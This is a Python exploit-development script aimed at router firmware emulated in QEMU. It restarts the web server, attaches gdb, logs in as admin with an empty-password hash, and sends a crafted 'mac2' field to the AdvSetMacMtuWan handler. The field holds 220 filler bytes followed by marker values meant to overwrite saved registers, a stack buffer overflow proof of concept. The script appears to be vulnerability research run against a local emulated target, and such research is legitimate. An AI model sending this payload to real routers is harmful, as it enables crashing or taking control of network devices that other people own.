#!/usr/bin/env python3
"""Restart httpd in the guest, attach gdb to qemu, login, and send a request."""
import hashlib, socket, subprocess, sys, time
import requests

SOCK = '/tmp/ac9x.S1'
CMD = '/tmp/ac9cmd.txt'

def serial_cmd(c, wait=2.0):
    open(CMD, 'w').write(c)
    time.sleep(wait)
    return None

def restart_httpd():
    serial_cmd('killall httpd 2>/dev/null; sleep 1; /bin/httpd &', wait=5)

def login():
    s = requests.Session()
    r = s.post('http://127.0.0.1:8080/login/Auth',
               data={'username': 'admin', 'password': hashlib.md5(b'').hexdigest()},
               timeout=8, allow_redirects=False)
    ck = r.headers.get('Set-Cookie', '').split(';')[0]
    s.headers['Cookie'] = ck
    return s

if __name__ == '__main__':
    payload_len = sys.argv[1] if len(sys.argv) > 1 else '0'
    restart_httpd()
    for _ in range(10):
        try:
            requests.get('http://127.0.0.1:8080/', timeout=3)
            break
        except Exception:
            time.sleep(1)
    print('httpd up', flush=True)

    gdb = subprocess.Popen(['bash', 'gdb_trace.sh'],
                           stdout=open('/tmp/gdb_trace.log', 'wb'),
                           stderr=subprocess.STDOUT)
    time.sleep(8)

    s = login()
    print('logged in', s.headers.get('Cookie'), flush=True)
    n = int(payload_len)
    data = {'SET': 'a'}
    if n:
        import struct
        data['mac2'] = b'A' * 220 + struct.pack('<II', 0x42424242, 0x43434343) + b'D' * n
    try:
        r = s.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan', data=data, timeout=15)
        print('handler:', r.status_code, r.text[:120], flush=True)
    except Exception as e:
        print('handler:', type(e).__name__, flush=True)
    time.sleep(4)
    gdb.kill()
    import os
    os.system('grep -av libselinux /tmp/gdb_trace.log | tail -60')
